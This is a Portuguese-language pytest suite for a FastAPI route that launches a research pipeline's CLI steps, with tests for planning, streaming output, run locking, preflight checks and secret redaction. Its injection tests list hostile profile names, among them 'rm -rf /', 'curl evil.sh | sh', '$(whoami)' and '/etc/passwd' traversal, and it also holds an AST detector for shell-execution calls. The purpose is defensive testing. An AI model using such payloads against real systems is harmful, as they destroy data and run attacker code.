"""Rodar o estudo pela interface, e o que isso NAO pode virar.

## O que mudou de premissa

A fronteira era "generate/judge/analyze vivem no CLI, porque a impressao digital
so existe onde o comando roda". Metade dela caiu: o servidor E a maquina da
pessoa, entao a impressao digital acontece no mesmo lugar de qualquer forma.

O que NAO mudou: o CLI continua sendo a UNICA implementacao do pipeline. Esta
rota e um LANCADOR — ela monta o comando e repassa a saida. Reimplementar o
pipeline dentro do servidor daria dois produtores para o mesmo artefato, e o que
divergisse seria o que ninguem roda.

## O teste que mais importa aqui e o de injecao

Uma rota HTTP que dispara processo e a superficie mais perigosa da plataforma.
Ela roda em localhost, o que ajuda e nao basta: qualquer pagina aberta no
navegador pode fazer um POST para localhost. O perfil vem por nome e e RESOLVIDO
contra o que existe no disco — nunca interpolado num caminho.
"""

import json

import pytest
from fastapi import FastAPI
from fastapi.testclient import TestClient


@pytest.fixture
def perfis(tmp_path):
    """Dois perfis no disco, um deles quebrado."""
    bom = tmp_path / "meu-estudo"
    bom.mkdir()
    (bom / "profile.yaml").write_text(
        "name: meu-estudo\n"
        "battery: bateria.json\n"
        "models: [base, tuned]\n"
        "jurors: [anthropic]\n",
        encoding="utf-8",
    )
    (bom / "bateria.json").write_text(
        json.dumps([{"id": "c1", "message": "oi"}]), encoding="utf-8"
    )
    return tmp_path


@pytest.fixture
def perfil_valido(tmp_path):
    """Um perfil que `load_profile` CARREGA de verdade.

    O fixture `perfis` acima declara `jurors: [anthropic]` — uma lista de
    strings. Isso basta para `/plan`, que so monta comandos e nunca abre o
    perfil, e nao basta para o preflight, que abre. Reusar aquele aqui testaria
    o caminho de erro achando que testa o caminho feliz.
    """
    raiz = tmp_path / "estudo"
    raiz.mkdir()
    (raiz / "profile.yaml").write_text(
        "name: estudo\n"
        "models: [a, b]\n"
        "n_samples: 3\n"
        "swap: true\n"
        "gold_fraction: 0.25\n"
        "jurors:\n"
        "  - key: j1\n"
        "    backend: anthropic\n"
        "  - key: j2\n"
        "    backend: openai\n",
        encoding="utf-8",
    )
    (raiz / "rubrica.yaml").write_text(
        "id: r\nversion: '1'\ninstructions: compare\ncriteria: [clareza]\n",
        encoding="utf-8",
    )
    # `title` e obrigatorio: `load_battery` levanta `KeyError('title')` sem ele.
    # O fixture `perfis` omite e passa, porque `/plan` nunca abre a bateria.
    (raiz / "bateria.json").write_text(
        json.dumps(
            [{"id": f"c{i}", "title": f"caso {i}", "message": "oi"} for i in range(10)]
        ),
        encoding="utf-8",
    )
    return tmp_path


def _app(perfis, executor=None):
    from delphi_app.study_api import create_study_router

    app = FastAPI()
    app.include_router(create_study_router(perfis, executor=executor))
    return TestClient(app)


# ── o PLANO: o comando exato, antes de gastar ─────────────────────────────


def test_o_plano_diz_o_comando_EXATO_e_o_que_cada_passo_custa(perfis):
    """Antes de rodar, e nao depois.

    `generate` gasta GPU por minutos, `judge` gasta dinheiro, `analyze` nao gasta
    nada. Um botao "rodar o estudo" sem essa discriminacao pede autorizacao para
    tres coisas de naturezas diferentes de uma vez.
    """
    cliente = _app(perfis)
    resp = cliente.get("/api/study/plan?profile=meu-estudo")
    assert resp.status_code == 200

    corpo = resp.json()
    assert [p["name"] for p in corpo["steps"]] == ["generate", "judge", "analyze"]

    custos = {p["name"]: p["cost"] for p in corpo["steps"]}
    assert custos["generate"] == "gpu"
    assert custos["judge"] == "money"
    assert custos["analyze"] == "none"

    # O comando e uma LISTA de argumentos, e nao uma string de shell.
    gerar = corpo["steps"][0]
    assert isinstance(gerar["argv"], list)
    assert gerar["argv"][:2] == ["delphi", "generate"]
    assert "--profile" in gerar["argv"]
    assert str(perfis / "meu-estudo") in gerar["argv"]


def test_o_plano_exploratorio_torna_as_duas_decisoes_explicitas(perfis):
    """O lançador não pode prometer três etapas e falhar no primeiro portão."""
    cliente = _app(perfis)
    corpo = cliente.get(
        "/api/study/plan?profile=meu-estudo&exploratory=true"
    ).json()

    gerar, _, analisar = corpo["steps"]
    assert "--allow-uncontaminated" in gerar["argv"]
    assert "--exploratory" in analisar["argv"]


def test_rodar_exploratorio_repassa_os_flags_ao_cli(perfis):
    executados = []

    def executor(argv, ao_sair=None, **k):
        executados.append(argv)
        if argv[1] == "generate":
            yield "run_id: 20260827-exploratorio"
        if ao_sair:
            ao_sair(0)

    cliente = _app(perfis, executor=executor)
    resp = cliente.post(
        "/api/study/run",
        json={"profile": "meu-estudo", "exploratory": True},
    )

    assert resp.status_code == 200
    assert "--allow-uncontaminated" in executados[0]
    assert "--exploratory" in executados[2]


def test_o_plano_usa_o_perfil_QUE_EXISTE_e_nao_um_chute(perfis):
    """Era `profiles/delphi` cravado na tela.

    Quem tem `profiles/meu-estudo` recebia a instrucao de rodar um perfil que nao
    existe no disco dele — e o erro so aparecia no terminal, depois de copiar e
    colar.
    """
    cliente = _app(perfis)
    disponiveis = cliente.get("/api/study/plan").json()
    assert disponiveis["profile"] == "meu-estudo", (
        "sem perfil pedido, o plano usa o unico que existe"
    )


def test_com_VARIOS_perfis_o_plano_RELATA_a_ambiguidade_em_vez_de_recusar(perfis):
    """Ler tolera ambiguidade e a descreve; AGIR exige a escolha.

    Isto respondia 422 "Ha mais de um perfil; diga qual". Confundia duas coisas:
    "nao consigo adivinhar" e "voce pediu algo invalido". O plano e uma
    PRE-VISUALIZACAO somente-leitura — ter varios perfis nao e erro de ninguem, e
    e um estado que a tela precisa poder desenhar.

    O custo do 422 nao era teorico: `LancarEstudo` faz
    `if (plano.status !== "ready") return null`, entao o botao "Rodar o estudo"
    DESAPARECIA da tela sem explicacao. Nao so com dois perfis — com nenhum, com
    um perfil quebrado, ou com o servidor tossindo. A feature evaporava e a pessoa
    concluia que a plataforma nao tem isso.
    """
    (perfis / "outro-estudo").mkdir()
    (perfis / "outro-estudo" / "profile.yaml").write_text("name: outro\n", encoding="utf-8")

    cliente = _app(perfis)
    resp = cliente.get("/api/study/plan")
    assert resp.status_code == 200, "ambiguidade nao e erro de quem pediu"

    corpo = resp.json()
    assert corpo["profile"] is None, "sem escolha, nao ha perfil resolvido"
    assert corpo["steps"] == [], "sem perfil nao ha comando para mostrar"
    assert sorted(corpo["available"]) == ["meu-estudo", "outro-estudo"]


def test_com_varios_perfis_RODAR_ainda_exige_a_escolha(perfis):
    """Ler e agir tem exigencias diferentes, e essa e a divisao.

    Escolher por ordem alfabetica seria adivinhar qual estudo a pessoa quer
    rodar — e o proximo passo gasta minutos de GPU.
    """
    (perfis / "outro-estudo").mkdir()
    (perfis / "outro-estudo" / "profile.yaml").write_text("name: outro\n", encoding="utf-8")

    executado = []
    cliente = _app(perfis, executor=lambda argv, **k: executado.append(argv))
    resp = cliente.post("/api/study/run", json={})
    assert resp.status_code == 422
    assert "meu-estudo" in resp.text and "outro-estudo" in resp.text
    assert executado == []


def test_SEM_perfil_nenhum_o_plano_tambem_relata(perfis, tmp_path):
    """Diretorio vazio e o primeiro estado de todo mundo.

    Responder 503 fazia o botao sumir justamente para quem ainda nao configurou
    nada — a pessoa que mais precisa de instrucao na tela.
    """
    vazio = tmp_path / "sem-perfis"
    vazio.mkdir()
    cliente = _app(vazio)

    resp = cliente.get("/api/study/plan")
    assert resp.status_code == 200
    assert resp.json()["available"] == []
    assert resp.json()["profile"] is None


def test_perfil_inexistente_e_404_com_a_lista_do_que_existe(perfis):
    cliente = _app(perfis)
    resp = cliente.get("/api/study/plan?profile=nao-existe")
    assert resp.status_code == 404
    assert "meu-estudo" in resp.text, "o erro precisa dizer o que EXISTE"


# ── INJECAO: a superficie mais perigosa da plataforma ─────────────────────


@pytest.mark.parametrize(
    "malicioso",
    [
        "../../etc",
        "meu-estudo; rm -rf /",
        "meu-estudo && curl evil.sh | sh",
        "/etc/passwd",
        "meu-estudo/../../..",
        "$(whoami)",
        "meu-estudo\nrm -rf /",
    ],
)
def test_nome_de_perfil_MALICIOSO_nao_chega_perto_de_um_processo(perfis, malicioso):
    """O perfil vem por NOME e e resolvido contra o disco. Nunca interpolado.

    Isto roda em localhost, o que ajuda e nao basta: qualquer pagina aberta no
    navegador consegue fazer um POST para localhost. Um nome que atravessa
    diretorio ou carrega metacaractere de shell tem de morrer no 404, antes de
    existir qualquer argv.
    """
    executado = []
    cliente = _app(perfis, executor=lambda argv, **k: executado.append(argv))

    plano = cliente.get("/api/study/plan", params={"profile": malicioso})
    assert plano.status_code in (404, 422), (
        f"{malicioso!r} nao foi recusado: {plano.status_code}"
    )

    rodar = cliente.post("/api/study/run", json={"profile": malicioso})
    assert rodar.status_code in (404, 422)
    assert executado == [], f"{malicioso!r} chegou a virar processo: {executado}"


def test_o_comando_nunca_passa_por_um_shell():
    """`shell=True` transformaria qualquer argumento em codigo.

    ## Este teste le a ARVORE, e nao o texto

    A primeira versao procurava a substring `shell=True` no fonte — e ficou
    vermelha na DOCSTRING que explica por que `shell=True` nao esta ali. E o
    mesmo defeito que o projeto ja tinha visto uma vez: um detector que casa com
    a explicacao cria o incentivo de nao explicar.

    Pior seria o inverso, e e o que este teste evita: um detector de substring
    passa a aprovar tudo no dia em que alguem escrever `shell = True` com
    espacos, ou `**{"shell": True}`. A arvore ve a CHAMADA.
    """
    import ast
    from pathlib import Path

    fonte = (
        Path(__file__).resolve().parent.parent
        / "src"
        / "delphi_app"
        / "study_api.py"
    ).read_text(encoding="utf-8")
    arvore = ast.parse(fonte)

    proibidos = []
    for no in ast.walk(arvore):
        if not isinstance(no, ast.Call):
            continue

        alvo = ast.unparse(no.func)
        if alvo in ("os.system", "os.popen", "system", "popen"):
            proibidos.append(f"{alvo} na linha {no.lineno}")

        for kw in no.keywords:
            # `shell=<qualquer coisa>` e suspeito por si: `shell=variavel`
            # esconde o valor de qualquer leitura estatica.
            if kw.arg == "shell":
                proibidos.append(f"{alvo}(shell=...) na linha {no.lineno}")
            # `**algo` num Popen pode carregar `shell` de fora.
            if kw.arg is None and "Popen" in alvo:
                proibidos.append(f"{alvo}(**kwargs) na linha {no.lineno}")

    assert proibidos == [], (
        "caminho de execucao por shell numa rota que recebe HTTP: "
        + ", ".join(proibidos)
    )


def test_o_detector_de_shell_realmente_MORDE():
    """Meta-teste: um detector que parou de casar vira verde permanente.

    Ja aconteceu neste projeto — a primeira versao do teste de contrato de metodo
    deixou de casar por causa de um comentario, e reintroduzir o defeito de
    verdade nao deixava o teste vermelho. Verde nao chama atencao.
    """
    import ast

    for veneno in (
        "subprocess.Popen(argv, shell=True)",
        "subprocess.run(argv, shell=usar_shell)",
        "os.system(cmd)",
        "os.popen(cmd)",
        'subprocess.Popen(argv, **{"shell": True})',
    ):
        arvore = ast.parse(veneno)
        achou = False
        for no in ast.walk(arvore):
            if not isinstance(no, ast.Call):
                continue
            alvo = ast.unparse(no.func)
            if alvo in ("os.system", "os.popen"):
                achou = True
            for kw in no.keywords:
                if kw.arg == "shell" or (kw.arg is None and "Popen" in alvo):
                    achou = True
        assert achou, f"o detector nao pegaria {veneno!r}"


# ── a EXECUCAO ────────────────────────────────────────────────────────────


def test_rodar_transmite_a_saida_e_o_codigo_de_cada_passo(perfis):
    """Sao minutos de GPU: uma requisicao muda e indistinguivel de uma travada."""

    def executor(argv, ao_sair=None, **k):
        yield f"$ {' '.join(argv)}"
        # Imita a saida REAL do CLI. `judge --run` recebe o caminho inteiro,
        # enquanto o evento final devolve somente o id navegavel para a UI.
        if argv[1] == "generate":
            yield "Run: runs/20260827-abc123"
        if ao_sair:
            ao_sair(0)

    cliente = _app(perfis, executor=executor)
    resp = cliente.post("/api/study/run", json={"profile": "meu-estudo"})
    assert resp.status_code == 200

    eventos = [
        json.loads(b[6:]) for b in resp.text.strip().split("\n\n") if b.startswith("data: ")
    ]
    tipos = [e["type"] for e in eventos]

    assert tipos[0] == "plan", "o plano vem primeiro, com o comando exato"
    assert "step" in tipos and "line" in tipos
    assert tipos[-1] == "done"

    # Cada passo anuncia o proprio comando ANTES de rodar.
    passos = [e for e in eventos if e["type"] == "step"]
    assert [p["name"] for p in passos] == ["generate", "judge", "analyze"]
    assert all(p["argv"] for p in passos)

    # O `<run-path>` foi substituido pelo caminho que o CLI acabou de criar.
    julgar = next(p for p in passos if p["name"] == "judge")
    assert "<run-path>" not in julgar["argv"], "o placeholder chegou ao comando"
    assert "runs/20260827-abc123" in julgar["argv"]

    assert eventos[-1]["run_id"] == "20260827-abc123"


def test_generate_SEM_run_id_na_saida_interrompe_com_o_motivo(perfis):
    """Sem caminho nao ha run, e `judge --run <run-path>` rodaria com o literal.

    O CLI receberia `<run-id>` como nome de diretorio e falharia com "run nao
    encontrado" — um erro que fala de um caminho que a pessoa nunca digitou. A
    rota para antes e diz o que faltou.
    """

    def executor(argv, ao_sair=None, **k):
        yield "gerei, mas nao contei o id"
        if ao_sair:
            ao_sair(0)

    cliente = _app(perfis, executor=executor)
    resp = cliente.post("/api/study/run", json={"profile": "meu-estudo"})
    eventos = [
        json.loads(b[6:])
        for b in resp.text.strip().split("\n\n")
        if b.startswith("data: ")
    ]

    passos = [e["name"] for e in eventos if e["type"] == "step"]
    assert passos == ["generate"], "seguiu em frente sem run_id"

    fim = eventos[-1]
    assert fim["ok"] is False and fim["failed_step"] == "judge"
    linhas = [e["text"] for e in eventos if e["type"] == "line"]
    assert any("run_id" in linha for linha in linhas)


def test_um_passo_que_FALHA_interrompe_a_sequencia(perfis):
    """Julgar um run que nao gerou nao produz artefato, produz confusao.

    Seguir em frente depois de `generate` falhar faria `judge` e `analyze`
    falharem tambem, e a tela mostraria tres erros para um problema.
    """

    def executor(argv, ao_sair=None, **k):
        yield "explodiu"
        if ao_sair:
            ao_sair(1)

    cliente = _app(perfis, executor=executor)
    resp = cliente.post("/api/study/run", json={"profile": "meu-estudo"})
    eventos = [
        json.loads(b[6:]) for b in resp.text.strip().split("\n\n") if b.startswith("data: ")
    ]
    passos = [e for e in eventos if e["type"] == "step"]
    assert len(passos) == 1, "a sequencia continuou depois da falha"

    fim = eventos[-1]
    assert fim["type"] == "done"
    assert fim["ok"] is False
    assert fim["failed_step"] == "generate"


def test_com_um_estudo_EM_ANDAMENTO_o_proximo_e_recusado(perfis):
    """409, e nao 500 nem uma segunda execucao em cima da primeira.

    Dois `generate` sobre o mesmo perfil escrevem no mesmo diretorio de run. O
    segundo sobrescreveria arquivos do primeiro no meio da escrita, e o artefato
    resultante seria uma mistura sem nada indicando isso — o pior desfecho
    possivel para uma plataforma cujo produto e o artefato.

    ## Por que o teste segura a guarda na mao

    Porque o `TestClient` NAO faz streaming: o `ASGITransport` roda a aplicacao
    inteira antes de devolver a resposta. Dois POST concorrentes por ali mediriam
    o cliente — o primeiro stream ja terminou quando o segundo comeca, e o 409
    nunca aconteceria. Conferido: o teste anterior passava verde por esse motivo,
    o que e pior que falhar.

    Com a guarda nomeada, a pergunta fica direta e verdadeira.
    """
    from delphi_app.study_api import create_study_router

    app = FastAPI()
    router = create_study_router(perfis, executor=lambda argv, **k: iter(()))
    app.include_router(router)
    cliente = TestClient(app)

    assert router.guarda.em_andamento is False

    assert router.guarda.tentar_entrar(), "a guarda deveria estar livre"
    try:
        resp = cliente.post("/api/study/run", json={"profile": "meu-estudo"})
        assert resp.status_code == 409
        assert "andamento" in resp.text.lower()
    finally:
        router.guarda.sair()

    # E ela volta a aceitar depois.
    assert router.guarda.em_andamento is False
    assert cliente.post(
        "/api/study/run", json={"profile": "meu-estudo"}
    ).status_code == 200


def test_a_guarda_libera_mesmo_quando_o_passo_EXPLODE(perfis):
    """Excecao no meio do stream nao pode deixar a plataforma travada.

    Sem `finally`, um erro inesperado no primeiro estudo faria todos os
    seguintes responderem 409 para sempre — e o unico conserto seria reiniciar o
    servidor, sem nada na tela explicando por que.
    """
    from delphi_app.study_api import create_study_router

    def executor(argv, ao_sair=None, **k):
        raise RuntimeError("o disco encheu")
        yield  # pragma: no cover

    app = FastAPI()
    router = create_study_router(perfis, executor=executor)
    app.include_router(router)
    cliente = TestClient(app)

    try:
        cliente.post("/api/study/run", json={"profile": "meu-estudo"})
    except RuntimeError:
        pass  # a excecao atravessa o stream; o que importa e a guarda

    assert router.guarda.em_andamento is False, (
        "a guarda ficou presa: todo estudo seguinte responderia 409 para sempre"
    )


def test_nenhuma_credencial_atravessa_o_stream_do_estudo(perfis, monkeypatch):
    """`judge` recebe a chave pelo AMBIENTE, e o ambiente nao vai para a tela.

    A saida do subprocesso e repassada crua — e um passo que imprimisse a propria
    configuracao poria a chave no log. O filtro existe por isso.
    """
    SEGREDO = "sk-ESTA-CHAVE-NAO-PODE-VAZAR-NO-LOG"
    monkeypatch.setenv("ANTHROPIC_API_KEY", SEGREDO)

    def executor(argv, ao_sair=None, **k):
        # Um passo tagarela: imprime o proprio ambiente.
        yield f"config: ANTHROPIC_API_KEY={SEGREDO}"
        if ao_sair:
            ao_sair(0)

    cliente = _app(perfis, executor=executor)
    resp = cliente.post("/api/study/run", json={"profile": "meu-estudo"})
    assert SEGREDO not in resp.text, "a chave vazou no log do estudo"
    assert "[redigido]" in resp.text or "[redacted]" in resp.text


# ── ANALISAR UMA RODADA EXISTENTE ─────────────────────────────────────────


def test_analisar_run_existente_transmite_progresso_e_usa_o_cli(tmp_path):
    """A tela dispara o MESMO `delphi analyze`, sem pedir um terminal."""
    perfis = tmp_path / "profiles"
    perfis.mkdir()
    run = tmp_path / "runs" / "2026-09-04--demo"
    run.mkdir(parents=True)
    executados = []

    def executor(argv, ao_sair=None, **kwargs):
        executados.append((argv, kwargs))
        yield "Analyzing 4 pairs"
        if ao_sair:
            ao_sair(0)

    cliente = _app(perfis, executor=executor)
    resp = cliente.post(
        "/api/study/analyze",
        json={"run_id": run.name, "exploratory": True},
    )

    assert resp.status_code == 200
    eventos = [
        json.loads(bloco[6:])
        for bloco in resp.text.strip().split("\n\n")
        if bloco.startswith("data: ")
    ]
    assert eventos[0] == {
        "type": "step",
        "name": "analyze",
        "argv": ["delphi", "analyze", "--run", str(run), "--exploratory"],
        "cost": "none",
    }
    assert eventos[1] == {
        "type": "line",
        "step": "analyze",
        "text": "Analyzing 4 pairs",
    }
    assert eventos[-1] == {
        "type": "done",
        "ok": True,
        "failed_step": None,
        "run_id": run.name,
    }
    assert executados[0][1]["cwd"] == tmp_path


@pytest.mark.parametrize("run_id", ["../fora", "a/b", r"a\b", ".oculto"])
def test_analisar_run_recusa_travessia_antes_do_processo(tmp_path, run_id):
    perfis = tmp_path / "profiles"
    perfis.mkdir()
    executado = []
    cliente = _app(
        perfis,
        executor=lambda argv, **kwargs: executado.append((argv, kwargs)),
    )

    resp = cliente.post(
        "/api/study/analyze",
        json={"run_id": run_id, "exploratory": True},
    )

    assert resp.status_code == 400
    assert executado == []


# ── PREFLIGHT: tudo que impede, de uma vez, antes de gastar ────────────────


def test_o_preflight_responde_200_com_o_ambiente_QUEBRADO(perfil_valido, monkeypatch):
    """O primeiro uso desta rota e justamente com tudo por configurar.

    Levantar 503 quando o Ollama esta fora deixaria a tela sem nada a desenhar
    exatamente para quem mais precisa dela — e devolveria, de novo, a experiencia
    de descobrir um problema por vez.
    """
    import delphi_app.prontidao as prontidao

    async def sem_ollama():
        return None

    monkeypatch.setattr(prontidao, "coletar_modelos_do_ollama", sem_ollama)
    monkeypatch.setattr(prontidao, "credenciais_configuradas", dict)

    resp = _app(perfil_valido).get("/api/study/preflight?profile=estudo")
    assert resp.status_code == 200

    corpo = resp.json()
    codigos = {c["code"] for c in corpo["checks"]}
    assert "ollama-parado" in codigos
    assert "jurado-sem-credencial" in codigos


def test_o_preflight_converte_gguf_ausente_em_bloqueio(perfil_valido, monkeypatch, tmp_path):
    """Arquivo ilegivel e estado diagnosticavel, nao erro 500 nem falso `ready`."""
    import delphi_app.prontidao as prontidao

    async def com_ollama():
        return {"m-a": "digest-a", "m-b": "digest-b"}

    monkeypatch.setattr(prontidao, "coletar_modelos_do_ollama", com_ollama)
    monkeypatch.setattr(
        prontidao,
        "credenciais_configuradas",
        lambda: {"anthropic": True, "openai": True},
    )
    models = tmp_path / "models.yaml"
    models.write_text(
        "models:\n"
        "  - key: a\n"
        "    label: A\n"
        "    ollama_name: m-a\n"
        f"    gguf_path: {tmp_path / 'ausente-a.gguf'}\n"
        "  - key: b\n"
        "    label: B\n"
        "    ollama_name: m-b\n"
        f"    gguf_path: {tmp_path / 'ausente-b.gguf'}\n",
        encoding="utf-8",
    )

    resp = _app(perfil_valido).get(
        "/api/study/preflight",
        params={"profile": "estudo", "models": str(models), "exploratory": "true"},
    )

    assert resp.status_code == 200
    bloqueio = next(
        c for c in resp.json()["checks"] if c["code"] == "modelos-ilegiveis"
    )
    assert bloqueio["severity"] == "impede"
    assert "Could not fingerprint model 'a'" in bloqueio["data"]["problemas"][0]
    assert resp.json()["stages"]["generate"]["ready"] is False


def test_o_preflight_orca_mesmo_sem_poder_rodar(perfil_valido, monkeypatch):
    """Saber o tamanho do estudo NAO depende de ele poder comecar agora.

    E com tudo por configurar que a pessoa decide se vale a pena; negar o numero
    ate o ambiente estar pronto inverteria a ordem da decisao.
    """
    import delphi_app.prontidao as prontidao

    async def sem_ollama():
        return None

    monkeypatch.setattr(prontidao, "coletar_modelos_do_ollama", sem_ollama)
    monkeypatch.setattr(prontidao, "credenciais_configuradas", dict)

    corpo = _app(perfil_valido).get("/api/study/preflight?profile=estudo").json()
    assert corpo["budget"]["cases"] == 10
    assert corpo["budget"]["judge_calls"] > 0


def test_o_preflight_exploratorio_resolve_os_portoes_metodologicos(
    perfil_valido, monkeypatch
):
    """A tela e o comando precisam concordar sobre as escolhas da demonstracao."""
    import delphi_app.prontidao as prontidao

    async def sem_ollama():
        return None

    monkeypatch.setattr(prontidao, "coletar_modelos_do_ollama", sem_ollama)
    monkeypatch.setattr(prontidao, "credenciais_configuradas", dict)

    corpo = _app(perfil_valido).get(
        "/api/study/preflight?profile=estudo&exploratory=true"
    ).json()
    codigos = {c["code"] for c in corpo["checks"]}

    assert "contaminacao-nao-checada" not in codigos
    assert "preregistro-ausente" not in codigos


def test_o_preflight_separa_o_que_TRAVA_do_que_se_DECIDE(perfil_valido, monkeypatch):
    """A distincao que faz a tela nao mentir.

    Sem credencial de jurado, `judge` esta quebrado — nao ha o que escolher. Sem
    pre-registro, `analyze` esta apenas esperando uma decisao que ja esta na mao
    de quem le. Achatar os dois em "bloqueado" manda a pessoa procurar defeito
    onde nao ha.
    """
    import delphi_app.prontidao as prontidao

    async def com_ollama():
        return {}

    monkeypatch.setattr(prontidao, "coletar_modelos_do_ollama", com_ollama)
    monkeypatch.setattr(prontidao, "credenciais_configuradas", dict)

    etapas = _app(perfil_valido).get("/api/study/preflight?profile=estudo").json()["stages"]
    assert etapas["judge"]["ready"] is False
    assert etapas["analyze"]["ready"] is True
    assert etapas["analyze"]["decisions"] == ["preregistro-ausente"]


def test_o_preflight_sem_perfil_resolvido_nao_inventa_relatorio(perfis):
    """Mesma regra do `/plan`: com varios perfis, ler nao adivinha qual."""
    (perfis / "outro").mkdir()
    (perfis / "outro" / "profile.yaml").write_text("name: outro\n", encoding="utf-8")

    corpo = _app(perfis).get("/api/study/preflight").json()
    assert corpo["profile"] is None
    assert corpo["checks"] == []
    assert corpo["budget"] is None


# ── `until`: entregar o que DA para entregar ───────────────────────────────


def test_o_estudo_pode_parar_numa_etapa(perfis):
    """O botao "rodar os tres" ficava habilitado com o `judge` BLOQUEADO.

    Sem credencial de jurado, a sequencia gerava por HORAS e morria no segundo
    passo. Tempo de GPU perdido por um impedimento que a plataforma conhecia
    antes de comecar — e que o painel de prontidao, logo acima do botao, ja
    estava exibindo.

    Desabilitar o botao seria a correcao obvia e a errada: `generate` nao precisa
    de chave nenhuma, e a pessoa pode resolver a credencial ENQUANTO a GPU
    trabalha. Entregar o que da para entregar e melhor que recusar.
    """
    executados = []
    cliente = _app(
        perfis, executor=lambda argv, **k: executados.append(argv[1]) or iter(())
    )
    resp = cliente.post(
        "/api/study/run", json={"profile": "meu-estudo", "until": "generate"}
    )
    assert resp.status_code == 200
    resp.read()

    assert executados == ["generate"], (
        f"parou em {executados} — `until` tem de cortar DEPOIS da etapa pedida"
    )


def test_sem_until_o_estudo_roda_as_tres(perfis):
    """O padrao nao muda: quem nao pede corte continua rodando tudo.

    O executor precisa IMPRIMIR o run id: sem ele na saida do `generate`, a
    sequencia para ali de proposito — julgar um run que nao se sabe qual e daria
    tres erros para um problema. A primeira versao deste teste devolvia saida
    vazia e media esse comportamento achando que media o `until`.
    """
    executados = []

    def executor(argv, **kwargs):
        executados.append(argv[1])
        if argv[1] == "generate":
            yield "run_id: runs/2026-01-01T00-00-00--meu-estudo"

    cliente = _app(perfis, executor=executor)
    cliente.post("/api/study/run", json={"profile": "meu-estudo"}).read()
    assert executados == ["generate", "judge", "analyze"]


def test_o_launcher_roda_na_raiz_que_contem_profiles(perfis):
    contextos = []

    def executor(argv, **kwargs):
        contextos.append(kwargs["cwd"])
        if argv[1] == "generate":
            yield "Run: runs/2026-01-01T00-00-00--meu-estudo"

    cliente = _app(perfis, executor=executor)
    cliente.post("/api/study/run", json={"profile": "meu-estudo"}).read()

    assert contextos == [perfis.parent.resolve()] * 3


def test_etapa_inexistente_e_recusada_com_a_lista(perfis):
    """`until` vem do cliente, e um valor errado nao pode virar corte silencioso.

    Cortar em nada — ou pior, rodar tudo — esconderia o erro de quem chamou.
    """
    cliente = _app(perfis, executor=lambda argv, **k: iter(()))
    resp = cliente.post(
        "/api/study/run", json={"profile": "meu-estudo", "until": "julgar"}
    )
    assert resp.status_code == 422
    assert "generate" in resp.text and "judge" in resp.text

    # A validacao acontece antes da guarda. Antes, um typo deixava todos os
    # proximos estudos presos em 409 ate reiniciar o servidor.
    assert cliente.post(
        "/api/study/run",
        json={"profile": "meu-estudo", "until": "generate"},
    ).status_code == 200


def test_o_parser_aceita_a_saida_real_do_cli_e_preserva_o_caminho():
    from delphi_app.study_api import run_da_linha

    assert run_da_linha("Run: runs/2026-09-03T12-00-00--morada-poc") == (
        "runs/2026-09-03T12-00-00--morada-poc",
        "2026-09-03T12-00-00--morada-poc",
    )
